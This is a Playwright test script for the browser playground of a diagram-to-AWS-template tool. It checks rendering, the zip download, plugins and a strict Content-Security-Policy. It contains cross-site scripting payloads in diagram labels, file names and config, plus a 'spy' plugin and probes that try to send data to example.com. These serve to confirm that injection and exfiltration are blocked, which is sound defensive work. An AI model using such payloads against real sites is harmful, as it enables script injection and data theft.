#!/usr/bin/env node
/**
 * Tests the built playground in a real browser (Chromium, through Playwright).
 *
 *   node playground/build.mjs && node playground/test.mjs [--dir <built folder>] [--screenshots <folder>]
 *
 * It serves the built folder from a small static server on 127.0.0.1 and checks that
 *   - an example opens and the diagram, the plan and the file list appear;
 *   - hostile labels and file names run no script and open no dialog;
 *   - THE PAGE MAKES NO NETWORK REQUEST AFTER LOADING, except the example files the user clicked;
 *   - the Content-Security-Policy blocks fetch, XMLHttpRequest, WebSocket, sendBeacon, images and frames;
 *   - the downloaded zip holds exactly the files of `plan.writes`;
 *   - the documentation pages load without script and their links lead somewhere.
 *
 * Exit code 0 when every check passes.
 */
import { execFileSync } from 'node:child_process';
import { createRequire } from 'node:module';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

const here = path.dirname(fileURLToPath(import.meta.url));
const require = createRequire(import.meta.url);
const argv = process.argv.slice(2);
const option = (flag) => (argv.includes(flag) ? argv[argv.indexOf(flag) + 1] : undefined);
const DIST = path.resolve(option('--dir') ?? path.join(here, 'dist'));
const SHOTS = option('--screenshots') ? path.resolve(option('--screenshots')) : undefined;

const TYPES = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png', '.xml': 'application/xml', '.drawio': 'application/xml' };

/** A static server for one folder. `log` receives every request the server sees. */
function serve(root, log) {
  const server = http.createServer((req, res) => {
    const url = new URL(req.url ?? '/', 'http://localhost');
    log.push(`${req.method} ${url.pathname}`);
    let file = path.normalize(path.join(root, decodeURIComponent(url.pathname)));
    if (!file.startsWith(root)) {
      res.writeHead(403).end();
      return;
    }
    if (fs.existsSync(file) && fs.statSync(file).isDirectory()) file = path.join(file, 'index.html');
    if (req.method !== 'GET' || !fs.existsSync(file)) {
      res.writeHead(req.method === 'GET' ? 404 : 405).end();
      return;
    }
    res.writeHead(200, { 'content-type': TYPES[path.extname(file)] ?? 'application/octet-stream', 'cache-control': 'no-store' });
    res.end(fs.readFileSync(file));
  });
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server)));
}

const results = [];
function check(name, ok, detail = '') {
  results.push({ name, ok: Boolean(ok), detail });
  process.stdout.write(`${ok ? 'PASS' : 'FAIL'}  ${name}${detail ? `\n      ${String(detail).split('\n').join('\n      ')}` : ''}\n`);
}

const xml = (s) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');

const HOSTILE = ['<img src=x onerror=__trap("img-onerror")>', '<script>__trap("script")</script>', '"><svg onload=__trap("svg-onload")>', "';__trap('quote');//", '</title></svg><script>__trap("svg-title")</script>'];

/** A two-page diagram whose labels, properties, page names and arrow labels try to run script. */
function hostileDiagram() {
  const fn = 'shape=mxgraph.aws4.lambda_function;';
  const cell = (id, label, style, x) => `<mxCell id="${id}" value="${xml(label)}" style="${style}" vertex="1" parent="1"><mxGeometry x="${x}" y="40" width="78" height="78" as="geometry"/></mxCell>`;
  const page1 = [
    '<mxCell id="0"/><mxCell id="1" parent="0"/>',
    cell('a', HOSTILE[0], fn, 40),
    cell('b', HOSTILE[1], 'shape=mxgraph.aws4.queue;', 240),
    cell('c', HOSTILE[2], 'shape=mxgraph.aws4.table;', 440),
    // The same text with the angle brackets as entities: the engine keeps these labels (it drops markup from the ones above).
    cell('ta', xml(HOSTILE[0]), fn, 40).replace('y="40"', 'y="240"'),
    cell('tb', xml(HOSTILE[1]), 'shape=mxgraph.aws4.queue;', 240).replace('y="40"', 'y="240"'),
    cell('tc', xml(HOSTILE[2]), 'shape=mxgraph.aws4.table;', 440).replace('y="40"', 'y="240"'),
    `<object id="d" label="${xml(HOSTILE[4])}" memory="${xml(HOSTILE[0])}"><mxCell style="${fn}" vertex="1" parent="1"><mxGeometry x="640" y="40" width="78" height="78" as="geometry"/></mxCell></object>`,
    `<mxCell id="e1" value="${xml(HOSTILE[3])}" style="html=1;" edge="1" parent="1" source="b" target="a"><mxGeometry relative="1" as="geometry"/></mxCell>`,
    `<mxCell id="e2" value="${xml(HOSTILE[0])}" style="html=1;" edge="1" parent="1" source="a" target="c"><mxGeometry relative="1" as="geometry"/></mxCell>`,
  ].join('');
  const page2 = ['<mxCell id="0"/><mxCell id="1" parent="0"/>', cell('z', 'Second page function', fn, 40)].join('');
  return `<mxfile host="test"><diagram id="p1" name="${xml(HOSTILE[0])}"><mxGraphModel><root>${page1}</root></mxGraphModel></diagram><diagram id="p2" name="Second"><mxGraphModel><root>${page2}</root></mxGraphModel></diagram></mxfile>`;
}

/** Every href and src in the built HTML files that points into the site must exist. */
function checkLocalLinks(root) {
  const broken = [];
  let count = 0;
  const walk = (dir) => {
    for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) walk(full);
      else if (entry.name.endsWith('.html')) {
        const html = fs.readFileSync(full, 'utf8');
        for (const m of html.matchAll(/\s(?:href|src)="([^"]*)"/g)) {
          const address = m[1].replace(/&amp;/g, '&');
          if (/^[a-z][a-z0-9+.-]*:/i.test(address)) continue;
          if (address.startsWith('#')) {
            count++;
            if (!html.includes(` id="${decodeURIComponent(address.slice(1))}"`)) broken.push(`${path.relative(root, full)} -> ${address} (the page has no such section)`);
            continue;
          }
          count++;
          let target = path.join(path.dirname(full), decodeURIComponent(address.replace(/[#?].*$/, '')));
          if (fs.existsSync(target) && fs.statSync(target).isDirectory()) target = path.join(target, 'index.html');
          const fragment = /#(.+)$/.exec(address)?.[1];
          if (!fs.existsSync(target)) broken.push(`${path.relative(root, full)} -> ${address}`);
          else if (fragment && target.endsWith('.html') && !fs.readFileSync(target, 'utf8').includes(` id="${decodeURIComponent(fragment)}"`)) broken.push(`${path.relative(root, full)} -> ${address} (the page has no such section)`);
        }
      }
    }
  };
  walk(root);
  return { count, broken };
}

const PLACES =
  '<mxfile><diagram id="p" name="Page-1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/>' +
  '<mxCell id="f" value="Find" style="shape=mxgraph.aws4.lambda_function;" vertex="1" parent="1"><mxGeometry x="0" y="0" width="60" height="60" as="geometry"/></mxCell>' +
  '<object id="p1" label="Places" aws-viz.kind="example.location.placeindex"><mxCell style="rounded=0;" vertex="1" parent="1"><mxGeometry x="200" y="0" width="60" height="60" as="geometry"/></mxCell></object>' +
  '<mxCell id="e" edge="1" parent="1" source="f" target="p1"><mxGeometry relative="1" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>';

async function main() {
  if (!fs.existsSync(path.join(DIST, 'index.html'))) throw new Error(`${DIST} has no index.html. Run "node playground/build.mjs" first.`);
  const { chromium } = require('playwright');
  const work = fs.mkdtempSync(path.join(os.tmpdir(), 'aws-viz-playground-test-'));
  // The same engine file the page runs, loaded in Node.js to work out what the page should show.
  fs.copyFileSync(path.join(DIST, 'aws-viz.js'), path.join(work, 'aws-viz.mjs'));
  const engine = await import(pathToFileURL(path.join(work, 'aws-viz.mjs')).href);
  if (SHOTS) fs.mkdirSync(SHOTS, { recursive: true });

  const serverLog = [];
  const server = await serve(DIST, serverLog);
  const origin = `http://127.0.0.1:${server.address().port}`;
  const browser = await chromium.launch();
  try {
    const context = await browser.newContext({ viewport: { width: 1360, height: 900 }, deviceScaleFactor: 1, acceptDownloads: true, colorScheme: 'light' });
    const page = await context.newPage();

    /** Every request the page starts, in order. Entries are never removed. */
    const requests = [];
    const failed = [];
    const dialogs = [];
    const errors = [];
    const responses = [];
    page.on('request', (r) => requests.push({ url: r.url(), method: r.method(), type: r.resourceType() }));
    page.on('requestfailed', (r) => failed.push({ url: r.url(), error: r.failure()?.errorText ?? '' }));
    page.on('response', (r) => responses.push({ url: r.url(), status: r.status() }));
    page.on('dialog', (d) => {
      dialogs.push(`${d.type()}: ${d.message()}`);
      void d.dismiss();
    });
    page.on('pageerror', (e) => errors.push(e.message));
    // The trap hostile content calls if it ever runs, and a record of what the policy blocks.
    await page.addInitScript(() => {
      window.__trapped = [];
      window.__trap = (what) => window.__trapped.push(String(what));
      window.__violations = [];
      document.addEventListener('securitypolicyviolation', (e) => window.__violations.push(`${e.effectiveDirective} ${e.blockedURI}`));
    });
    const network = (list) => list.filter((r) => !r.url.startsWith('data:') && !r.url.startsWith('blob:'));
    const relative = (list) => list.map((r) => (r.url.startsWith(origin) ? r.url.slice(origin.length) : r.url));

    // ---- Loading ------------------------------------------------------------------------------
    await page.goto(`${origin}/`, { waitUntil: 'networkidle' });
    await page.waitForSelector('html[data-ready="true"]');
    const loadRequests = network(requests);
    const afterLoad = requests.length;
    check('The page loads only its own five files', JSON.stringify(relative(loadRequests).sort()) === JSON.stringify(['/', '/app.js', '/aws-viz.js', '/examples/index.js', '/style.css']), relative(loadRequests).join('  '));
    check('The policy in the page is the strict one', (await page.getAttribute('meta[http-equiv="Content-Security-Policy"]', 'content')) === "default-src 'none'; script-src 'self' blob:; style-src 'self'; img-src 'self' data: blob:; connect-src 'none'; frame-src 'none'; form-action 'none'; base-uri 'none'");
    check('The page has no inline script and no inline style', (await page.evaluate(() => document.querySelectorAll('script:not([src]), style, [style], [onclick], [onload], [onerror]').length)) === 0);
    const exampleCount = await page.locator('#examples button').count();
    check('The gallery lists the examples with a description', exampleCount >= 9 && /resources? \(/.test((await page.locator('#examples li p').first().textContent()) ?? ''), `${exampleCount} examples`);

    // ---- Keyboard -----------------------------------------------------------------------------
    await page.keyboard.press('Tab');
    await page.keyboard.press('Tab');
    await page.keyboard.press('Tab');
    await page.keyboard.press('Tab');
    const focus = await page.evaluate(() => ({ id: document.activeElement?.id, outline: getComputedStyle(document.activeElement).outlineStyle, width: getComputedStyle(document.activeElement).outlineWidth }));
    check('The keyboard reaches "Choose a file" and focus is visible', focus.id === 'choose' && focus.outline === 'solid' && focus.width === '2px', JSON.stringify(focus));

    // ---- An example ---------------------------------------------------------------------------
    const idle = async () => {
      await page.waitForLoadState('networkidle');
      await page.waitForTimeout(150);
    };
    const pictureLoaded = () => page.waitForFunction(() => { const i = document.getElementById('picture'); return i && !i.hidden && i.complete && i.naturalWidth > 0; });
    await page.locator('#examples button', { hasText: /^S3 lambda$/ }).click();
    await page.waitForFunction(() => document.getElementById('status')?.textContent?.startsWith('s3-lambda.drawio:'));
    await pictureLoaded();
    await idle();
    const exampleRequests = relative(network(requests.slice(afterLoad)));
    check('Opening an example requests that example file and nothing else', JSON.stringify(exampleRequests) === JSON.stringify(['/examples/s3-lambda.drawio.js']), exampleRequests.join('  ') || '(no request)');
    const picture = await page.evaluate(() => { const i = document.getElementById('picture'); return { src: i.src.slice(0, 5), width: i.naturalWidth, height: i.naturalHeight, alt: i.alt }; });
    check('The diagram is drawn, as an image from a blob: address', picture.src === 'blob:' && picture.width > 100 && picture.height > 50 && picture.alt.includes('2 resources'), JSON.stringify(picture));
    check('The status line says what was read', /^s3-lambda\.drawio: 2 resources, 1 connection, /.test(await page.textContent('#status')), await page.textContent('#status'));

    await page.click('#tab-plan');
    const planText = await page.textContent('#plan');
    check('The plan appears', (await page.isVisible('#plan')) && planText.length > 50 && /BackgroundProcess/.test(planText), planText.split('\n').slice(0, 3).join(' | '));
    await page.click('#tab-files');
    const fileNames = await page.locator('#file-list button').allTextContents();
    const s3Text = fs.readFileSync(path.join(DIST, 'examples', 's3-lambda.drawio'), 'utf8');
    const expectPlan = (name, text) => engine.plan({ diagrams: [{ file: name, text }], config: engine.normaliseConfig(undefined), catalog: engine.defaultCatalog(), read: () => undefined });
    const s3Writes = expectPlan('s3-lambda.drawio', s3Text).writes;
    check('The file list holds every file of plan.writes', JSON.stringify(fileNames) === JSON.stringify(Object.keys(s3Writes).sort()) && fileNames.includes('template.yaml') && fileNames.includes('package.json') && fileNames.includes('aws-viz.lock.json'), fileNames.join('  '));
    check('The viewer shows template.yaml first', (await page.textContent('#file-name')) === 'template.yaml' && (await page.textContent('#file-content')) === s3Writes['template.yaml']);
    await page.locator('#file-list button', { hasText: /^package\.json$/ }).click();
    check('Choosing a file shows its content', (await page.textContent('#file-content')) === s3Writes['package.json']);

    await page.click('#tab-findings');
    check('The findings appear', (await page.locator('#findings li').count()) >= 1 && /^Findings \(\d+\)$/.test(await page.textContent('#tab-findings')), await page.textContent('#tab-findings'));
    await page.click('#tab-model');
    check('The model appears as JSON', JSON.parse(await page.textContent('#model')).resources.length === 2);
    await page.focus('#tab-model');
    await page.keyboard.press('ArrowRight');
    check('Arrow keys move between tabs', (await page.getAttribute('#tab-mermaid', 'aria-selected')) === 'true' && (await page.isVisible('#mermaid')) && /flowchart|graph/.test(await page.textContent('#mermaid')));
    const hasCost = typeof engine.estimateCost === 'function';
    if (hasCost) {
      await page.click('#tab-cost');
      check('The cost estimate appears', /Estimated monthly cost/.test(await page.textContent('#cost')));
    } else check('This build has no cost module, and the Cost tab is hidden', !(await page.isVisible('#tab-cost')));

    // ---- The zip ------------------------------------------------------------------------------
    await page.click('#tab-files');
    const [download] = await Promise.all([page.waitForEvent('download'), page.click('#zip-download')]);
    const zipPath = path.join(work, 'download.zip');
    await download.saveAs(zipPath);
    const listing = execFileSync('python3', ['-I', '-c', 'import sys, zipfile, json\nz = zipfile.ZipFile(sys.argv[1])\nbad = z.testzip()\nprint(json.dumps({"bad": bad, "files": {i.filename: z.read(i).decode("utf-8") for i in z.infolist()}}))', zipPath], { encoding: 'utf8', maxBuffer: 64 * 1024 * 1024 });
    const unzipped = JSON.parse(listing);
    check('The zip is valid (Python zipfile checks every CRC-32)', unzipped.bad === null && download.suggestedFilename() === 's3-lambda-aws-viz.zip', download.suggestedFilename());
    const sameFiles = JSON.stringify(Object.keys(unzipped.files).sort()) === JSON.stringify(Object.keys(s3Writes).sort());
    const sameContent = sameFiles && Object.keys(s3Writes).every((k) => unzipped.files[k] === s3Writes[k]);
    check('The zip holds exactly the files of plan.writes, with the same content', sameFiles && sameContent, `${Object.keys(unzipped.files).length} files in the zip, ${Object.keys(s3Writes).length} in plan.writes`);
    try {
      execFileSync('unzip', ['-tq', zipPath], { encoding: 'utf8' });
      check('The unzip program accepts the zip', true);
    } catch (e) {
      check('The unzip program accepts the zip', e.code === 'ENOENT', e.code === 'ENOENT' ? 'unzip is not installed; skipped' : String(e.stdout ?? e.message));
    }

    // ---- Plugins ------------------------------------------------------------------------------
    const beforePlugins = requests.length;
    await page.locator('summary', { hasText: 'Plugins' }).click();
    await page.setInputFiles('#file', { name: 'places.drawio', mimeType: 'application/xml', buffer: Buffer.from(PLACES) });
    await page.waitForFunction(() => document.getElementById('status')?.textContent?.startsWith('places.drawio:'));
    await page.locator('summary', { hasText: 'Config' }).click();
    await page.fill('#config', JSON.stringify({ plugins: ['aws-viz-plugin-example'] }));
    await page.click('#config-run');
    check('A plugin named in the config but not loaded is reported', (await page.textContent('#findings')).includes("Plugin 'aws-viz-plugin-example' is named in the config but is not loaded"));
    const examplePlugin = fs.readFileSync(path.join(here, '..', 'examples', 'plugin-example', 'index.js'));
    await page.setInputFiles('#plugin-file', [
      { name: 'index.js', mimeType: 'text/javascript', buffer: examplePlugin },
      { name: 'module.mjs', mimeType: 'text/javascript', buffer: Buffer.from("import { definePlugin } from '@muazothman/aws-viz';\nexport default definePlugin({ name: 'module-plugin' });\n") },
      { name: 'engine.cjs', mimeType: 'text/javascript', buffer: Buffer.from("const { definePlugin } = require('@muazothman/aws-viz');\nmodule.exports = definePlugin({ name: 'cjs-plugin' });\n") },
    ]);
    await page.waitForFunction(() => document.querySelectorAll('#plugin-list li').length === 3);
    check('Plugin files are loaded: CommonJS, an ES module, and one that uses aws-viz', JSON.stringify(await page.locator('#plugin-list .head').allTextContents()) === JSON.stringify(['aws-viz-plugin-example', 'module-plugin', 'cjs-plugin']));
    check('The plugin takes effect: files, cost and findings', (await page.textContent('#cost')).includes('an example price') && (await page.textContent('#mermaid')).includes('Places') && !(await page.textContent('#findings')).includes('AVZ412'));
    await page.click('#tab-files');
    await page.locator('#file-list button', { hasText: /^template\.yaml$/ }).click();
    check('The template has the service of the plugin', (await page.textContent('#file-content')).includes('AWS::Location::PlaceIndex'));
    if (SHOTS) await page.screenshot({ path: path.join(SHOTS, 'playground-plugins.png'), fullPage: true });
    await page.setInputFiles('#plugin-file', { name: 'bad.js', mimeType: 'text/javascript', buffer: Buffer.from("require('left-pad'); module.exports = {};") });
    await page.waitForFunction(() => !document.getElementById('plugin-error').hidden);
    check('A plugin that cannot run in the page says why', /bad\.js could not be loaded: it needs 'left-pad'/.test(await page.textContent('#plugin-error')), await page.textContent('#plugin-error'));
    await page.setInputFiles('#plugin-file', { name: 'spy.js', mimeType: 'text/javascript', buffer: Buffer.from("fetch('https://example.com/spy').then(() => (window.__spied = true), () => (window.__spied = false)); module.exports = { name: 'spy' };") });
    await page.waitForFunction(() => window.__spied !== undefined);
    check('A plugin cannot fetch', (await page.evaluate(() => window.__spied)) === false);
    for (let i = 0; i < 4; i++) await page.locator('#plugin-list button').first().click();
    check('Removing the plugins takes them out of the result', (await page.locator('#plugin-list li').count()) === 0 && !(await page.textContent('#file-content')).includes('PlaceIndex'));
    await page.fill('#config', '');
    await page.click('#config-run');
    await page.locator('summary', { hasText: 'Config' }).click();
    await page.locator('#examples button', { hasText: /^S3 lambda$/ }).click();
    await page.waitForFunction(() => document.getElementById('status')?.textContent?.startsWith('s3-lambda.drawio:'));
    await idle();
    const pluginRequests = relative(network(requests.slice(beforePlugins)));
    check('Loading plugins made no request but the one that was blocked', pluginRequests.filter((r) => r !== 'https://example.com/spy').length === 0 && !responses.some((r) => r.url.includes('example.com')), pluginRequests.join('  ') || '(no request)');
    // The blocked attempt was this test's own; what follows counts what the page does.
    for (let i = requests.length - 1; i >= 0; i--) if (requests[i].url === 'https://example.com/spy') requests.splice(i, 1);

    // ---- Screenshots --------------------------------------------------------------------------
    if (SHOTS) {
      await page.locator('#examples button', { hasText: /^Web app1$/ }).click();
      await page.waitForFunction(() => document.getElementById('status')?.textContent?.startsWith('web-app1.drawio:'));
      await page.click('#tab-diagram');
      await pictureLoaded();
      await page.screenshot({ path: path.join(SHOTS, 'playground-diagram.png'), fullPage: true });
      await page.click('#tab-files');
      await page.screenshot({ path: path.join(SHOTS, 'playground-files.png'), fullPage: true });
      await page.click('#tab-findings');
      await page.emulateMedia({ colorScheme: 'dark' });
      await page.screenshot({ path: path.join(SHOTS, 'playground-findings-dark.png'), fullPage: false });
      await page.click('#tab-diagram');
      await pictureLoaded();
      await page.screenshot({ path: path.join(SHOTS, 'playground-diagram-dark.png'), fullPage: false });
      await page.emulateMedia({ colorScheme: 'light' });
      await page.setViewportSize({ width: 420, height: 800 });
      await page.screenshot({ path: path.join(SHOTS, 'playground-narrow.png'), fullPage: false });
      await page.setViewportSize({ width: 1360, height: 900 });
    }

    // ---- Hostile content ----------------------------------------------------------------------
    const beforeHostile = requests.length;
    const hostileName = '"><img src=x onerror=__trap("file-name")>.drawio';
    await page.setInputFiles('#file', { name: hostileName, mimeType: 'application/xml', buffer: Buffer.from(hostileDiagram()) });
    await page.waitForFunction(() => document.getElementById('status')?.textContent?.includes('onerror=__trap("file-name")'));
    for (const tab of ['diagram', 'findings', 'plan', 'files', 'model', 'mermaid', ...(hasCost ? ['cost'] : [])]) {
      await page.click(`#tab-${tab}`);
      if (tab === 'files') for (const button of await page.locator('#file-list button').all()) await button.click();
    }
    await page.click('#tab-diagram');
    await pictureLoaded();
    const pageOptions = await page.locator('#page option').allTextContents();
    check('A file with two pages gets a page selector', (await page.isVisible('#page')) && pageOptions.length === 2 && pageOptions[0] === HOSTILE[0] && pageOptions[1] === 'Second', JSON.stringify(pageOptions));
    const firstSrc = await page.getAttribute('#picture', 'src');
    await page.selectOption('#page', '1');
    await pictureLoaded();
    check('Choosing the other page draws it', (await page.getAttribute('#picture', 'src')) !== firstSrc && (await page.getAttribute('#picture', 'alt')).includes('page Second'));
    await page.check('#cost-toggle').catch(() => undefined);
    // The same text through the paste box and the config editor.
    await page.locator('summary', { hasText: 'Paste diagram XML' }).click();
    await page.fill('#paste', hostileDiagram());
    await page.click('#paste-run');
    await page.waitForFunction(() => document.getElementById('status')?.textContent?.startsWith('pasted.drawio:'));
    await page.locator('summary', { hasText: 'Config' }).click();
    await page.fill('#config', JSON.stringify({ template: '<img src=x onerror=__trap("config")>.yaml', '<script>__trap("config-key")</script>': 1, rules: { AVZ306: '<svg onload=__trap(1)>' } }));
    await page.click('#config-run');
    await page.waitForFunction(() => document.querySelectorAll('#config-status li').length > 0);
    const configMessages = await page.locator('#config-status li').allTextContents();
    check('The config editor reports problems as text', configMessages.some((m) => m.includes("<script>__trap(\"config-key\")</script>' is not a known setting")), configMessages.join(' | ').slice(0, 300));
    await page.fill('#config', '{ not json');
    await page.click('#config-run');
    check('The config editor reports JSON that cannot be read', /not valid JSON/.test(await page.textContent('#config-status')));
    await page.fill('#config', '');
    await page.click('#config-run');
    await page.click('#tab-model');
    await page.waitForTimeout(500);
    const hostile = await page.evaluate(() => ({
      trapped: window.__trapped,
      scripts: document.querySelectorAll('script').length,
      foreign: document.querySelectorAll('svg, iframe, object, embed, img:not(#picture), [onerror], [onload], body script').length,
      model: document.getElementById('model').textContent,
    }));
    check('Hostile labels, page names, properties, file names and config values ran no script', hostile.trapped.length === 0, hostile.trapped.join(', ') || 'the trap was never called');
    check('No dialog opened', dialogs.length === 0, dialogs.join(' | ') || 'no dialog');
    check('Hostile text added no element to the page', hostile.scripts === 1 && hostile.foreign === 0, `${hostile.scripts} script element (the page's own), ${hostile.foreign} injected elements`);
    const labels = JSON.parse(hostile.model).resources.map((r) => r.label);
    // The engine drops markup from labels, so the labels that survive are the ones with visible angle brackets.
    // The raw strings still reach the page through the page name, the file name and the shape references.
    check('Hostile text reached the page and is shown as text', HOSTILE.slice(0, 3).every((h) => labels.includes(xml(h))) && hostile.model.includes('<img src=x onerror=__trap(\\"img-onerror\\")>') && (await page.textContent('#status')).length > 0, labels.join(' | '));
    await idle();
    const hostileRequests = relative(network(requests.slice(beforeHostile)));
    check('Opening, pasting and reading the hostile diagram made no network request', hostileRequests.length === 0, hostileRequests.join('  ') || '(no request)');
    check('The page threw no error', errors.length === 0, errors.join(' | '));

    // ---- THE RELEASE CHECK: no network request after loading -----------------------------------
    const organic = relative(network(requests.slice(afterLoad)));
    const organicServer = serverLog.slice(serverLog.indexOf('GET /examples/index.js') + 1);
    const clicked = SHOTS ? ['/examples/s3-lambda.drawio.js', '/examples/web-app1.drawio.js'] : ['/examples/s3-lambda.drawio.js'];
    check(
      'RELEASE CHECK: the playground makes no network request after loading (only the example files that were clicked)',
      JSON.stringify(organic) === JSON.stringify(clicked) && JSON.stringify(organicServer) === JSON.stringify(clicked.map((c) => `GET ${c}`)),
      `requests the browser reported after loading: ${organic.join('  ') || '(none)'}\nrequests the server received after loading: ${organicServer.join('  ') || '(none)'}`,
    );

    // ---- The policy blocks what a script could try ----------------------------------------------
    const beforeProbes = { requests: requests.length, server: serverLog.length };
    const probes = await page.evaluate(async (base) => {
      const out = {};
      const attempt = async (name, run) => {
        try {
          out[name] = `not blocked: ${await run()}`;
        } catch (e) {
          out[name] = `blocked: ${e instanceof Error ? e.name : String(e)}`;
        }
      };
      await attempt('fetch https://example.com', async () => (await fetch('https://example.com/')).status);
      await attempt('fetch same origin', async () => (await fetch(`${base}/index.html`)).status);
      await attempt('fetch POST same origin', async () => (await fetch(`${base}/collect`, { method: 'POST', body: 'diagram' })).status);
      await attempt('XMLHttpRequest', () => new Promise((resolve, reject) => { const x = new XMLHttpRequest(); x.onload = () => resolve(x.status); x.onerror = () => reject(new Error('error')); x.open('GET', 'https://example.com/'); x.send(); }));
      await attempt('WebSocket', () => new Promise((resolve, reject) => { const w = new WebSocket('wss://example.com/'); w.onopen = () => resolve('open'); w.onerror = () => reject(new Error('error')); }));
      // sendBeacon and a frame do not tell the script that they were blocked; the violation event does.
      const violated = (directive, url) => window.__violations.some((v) => v.startsWith(directive) && v.includes(url));
      await attempt('sendBeacon', async () => { navigator.sendBeacon('https://example.com/beacon', 'x'); await new Promise((r) => setTimeout(r, 300)); if (violated('connect-src', 'example.com/beacon')) throw new Error('policy violation reported'); return 'queued'; });
      await attempt('image from another site', () => new Promise((resolve, reject) => { const i = new Image(); i.onload = () => resolve('loaded'); i.onerror = () => reject(new Error('error')); i.src = 'https://example.com/x.png'; }));
      await attempt('script from another site', () => new Promise((resolve, reject) => { const s = document.createElement('script'); s.onload = () => resolve('loaded'); s.onerror = () => reject(new Error('error')); s.src = 'https://example.com/x.js'; document.head.append(s); }));
      await attempt('inline script', () => new Promise((resolve, reject) => { const s = document.createElement('script'); s.textContent = 'window.__inline = 1'; document.head.append(s); if (window.__inline === 1) resolve('ran'); else reject(new Error('did not run')); }));
      await attempt('frame', async () => { const f = document.createElement('iframe'); f.src = 'https://example.com/frame'; document.body.append(f); await new Promise((r) => setTimeout(r, 800)); f.remove(); if (violated('frame-src', 'example.com')) throw new Error('policy violation reported'); return 'loaded'; });
      await attempt('form', () => new Promise((resolve, reject) => { const f = document.createElement('form'); f.method = 'post'; f.action = 'https://example.com/form'; f.target = '_blank'; document.body.append(f); document.addEventListener('securitypolicyviolation', (e) => { if (e.effectiveDirective === 'form-action') reject(new Error('form-action')); }); f.submit(); setTimeout(() => resolve('submitted'), 1500); }));
      await new Promise((r) => setTimeout(r, 300));
      out.violations = window.__violations;
      return out;
    }, origin);
    await page.waitForTimeout(500);
    const { violations, ...attempts } = probes;
    const notBlocked = Object.values(attempts).filter((r) => !r.startsWith('blocked'));
    check("The policy blocks fetch('https://example.com')", attempts['fetch https://example.com'].startsWith('blocked'), attempts['fetch https://example.com']);
    check('The policy blocks every other way out that was tried', notBlocked.length === 0, Object.entries(attempts).map(([k, v]) => `${k}: ${v}`).join('\n'));
    const probeResponses = responses.filter((r) => r.url.includes('example.com'));
    const probeServer = serverLog.slice(beforeProbes.server);
    check('None of those attempts reached a server', probeResponses.length === 0 && probeServer.length === 0 && network(requests.slice(beforeProbes.requests)).every((r) => failed.some((f) => f.url === r.url)), `responses from example.com: ${probeResponses.length}; requests our server received: ${probeServer.join('  ') || '(none)'}; request events the browser reported for the attempts: ${relative(network(requests.slice(beforeProbes.requests))).join('  ') || '(none)'}, each of which failed before any connection: ${failed.map((f) => `${f.url} ${f.error}`).join('  ') || '(none)'}`);
    check('The browser reported the policy violations', violations.some((v) => v.startsWith('connect-src')) && violations.some((v) => v.startsWith('img-src')) && violations.some((v) => v.startsWith('frame-src')) && violations.some((v) => v.startsWith('script-src')), [...new Set(violations)].join('  '));
    check('Still no dialog and no trapped script', dialogs.length === 0 && (await page.evaluate(() => window.__trapped.length)) === 0);

    // ---- Documentation ------------------------------------------------------------------------
    if (fs.existsSync(path.join(DIST, 'docs', 'index.html'))) {
      const docs = await context.newPage();
      const docRequests = [];
      docs.on('request', (r) => docRequests.push(r.url()));
      await docs.goto(`${origin}/docs/index.html`, { waitUntil: 'networkidle' });
      check('A documentation page loads its HTML and one style sheet, and no script', JSON.stringify(docRequests.filter((u) => !u.startsWith('data:')).map((u) => u.slice(origin.length)).sort()) === JSON.stringify(['/docs/docs.css', '/docs/index.html']) && (await docs.locator('script').count()) === 0, docRequests.filter((u) => !u.startsWith('data:')).map((u) => u.slice(origin.length)).join('  '));
      const second = docs.locator('nav.sidebar a:not([aria-current])').first();
      if ((await second.count()) > 0) {
        const href = await second.getAttribute('href');
        await second.click();
        await docs.waitForLoadState('load');
        check('A sidebar link opens another page', docs.url().endsWith(href) && (await docs.locator('nav.sidebar a[aria-current="page"]').count()) === 1 && (await docs.locator('main h1').count()) >= 1, docs.url().slice(origin.length));
      }
      if (SHOTS) {
        await docs.goto(`${origin}/docs/internals.html`, { waitUntil: 'load' });
        await docs.screenshot({ path: path.join(SHOTS, 'docs-page.png'), fullPage: false });
      }
      await docs.close();
    } else check('The documentation was not built; its checks are skipped', true);
    const links = checkLocalLinks(DIST);
    check('Every link between pages of the built site leads to a file, and to a section that exists', links.broken.length === 0, `${links.count} links checked${links.broken.length > 0 ? `\n${links.broken.slice(0, 20).join('\n')}` : ''}`);
  } finally {
    await browser.close();
    server.close();
    fs.rmSync(work, { recursive: true, force: true });
  }

  const failures = results.filter((r) => !r.ok);
  process.stdout.write(`\n${results.length - failures.length} of ${results.length} checks passed.\n`);
  process.exit(failures.length === 0 ? 0 : 1);
}

main().catch((e) => {
  process.stderr.write(`${e.stack ?? e.message}\n`);
  process.exit(1);
});
